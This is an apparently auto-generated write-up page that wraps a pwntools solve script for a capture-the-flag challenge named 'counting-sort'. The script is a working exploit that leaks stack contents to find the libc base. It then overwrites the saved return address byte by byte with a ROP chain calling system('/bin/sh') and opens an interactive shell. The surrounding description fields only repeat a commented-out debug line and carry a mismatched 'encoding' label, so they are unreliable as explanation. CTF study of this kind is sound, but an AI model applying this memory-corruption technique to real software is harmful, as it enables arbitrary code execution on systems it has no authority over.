# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B634B851399ED402`
> Repository: UofTCTF/uoftctf-2025-chals-public
> Original path: counting-sort/solve/solve.py
> Source: https://github.com/UofTCTF/uoftctf-2025-chals-public/blob/86cbd20dd46d8548862b448eb1730a1ee998cdb3/counting-sort/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Uoftctf 2025 Chals Public
**Difficulty:** 

## Description

r = gdb.debug("./chall_patched", gdbscript="""break *sort+623""")

## Concept

r = gdb.debug("./chall_patched", gdbscript="""break *sort+623""")

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

r = gdb.debug("./chall_patched", gdbscript="""break *sort+623""")

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
from pwn import *
import itertools

#r = gdb.debug("./chall_patched", gdbscript="""break *sort+623""")
r=process("./chall_patched")
context.binary = exe = ELF("./chall_patched")
libc = ELF("./libc.so.6")

r.send(b'\xf1'+bytes([0x18]*(256-(0xbc-0xa5))))
d = b''
try:
    while tmp:= r.recv(timeout=1): d+=tmp
except: pass

def grouper(n, iterable):
    args = [iter(iterable)] * n
    return zip(*args)

stack = bytearray([d.count(bytes([i])) for i in range(256)])
stackG = list(grouper(8, stack))
print([bytes(i).hex() for i in (stackG)])
libc.address = int.from_bytes(bytes(stackG[5]), 'little') - libc.sym['__libc_start_call_main'] - 122
saved_rip = bytes(stack[40:])
print(hex(libc.address))
print(saved_rip)
rop = ROP(libc)
rop.raw(rop.find_gadget(['ret']))
rop.system(next(libc.search(b'/bin/sh\0')))

target = rop.chain()

payload = b''
print(target)

for i, t, s in zip(range(len(target)), target, saved_rip):
    print(i, 32)
    r.send(b'\xf1'+bytes([0x18]*(256-(0xbc-0xa5)))+bytes([0x28+i]*((t-s)%256)))
    sleep(0.2)
    while tmp:= r.recv(timeout=0.2): pass

r.send(b'\xf1') # break the loop
while tmp:= r.recv(timeout=1): d+=tmp

r.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `UofTCTF/uoftctf-2025-chals-public`
- Path: `counting-sort/solve/solve.py`
- Commit: `86cbd20dd46d8548862b448eb1730a1ee998cdb3`
- URL: https://github.com/UofTCTF/uoftctf-2025-chals-public/blob/86cbd20dd46d8548862b448eb1730a1ee998cdb3/counting-sort/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
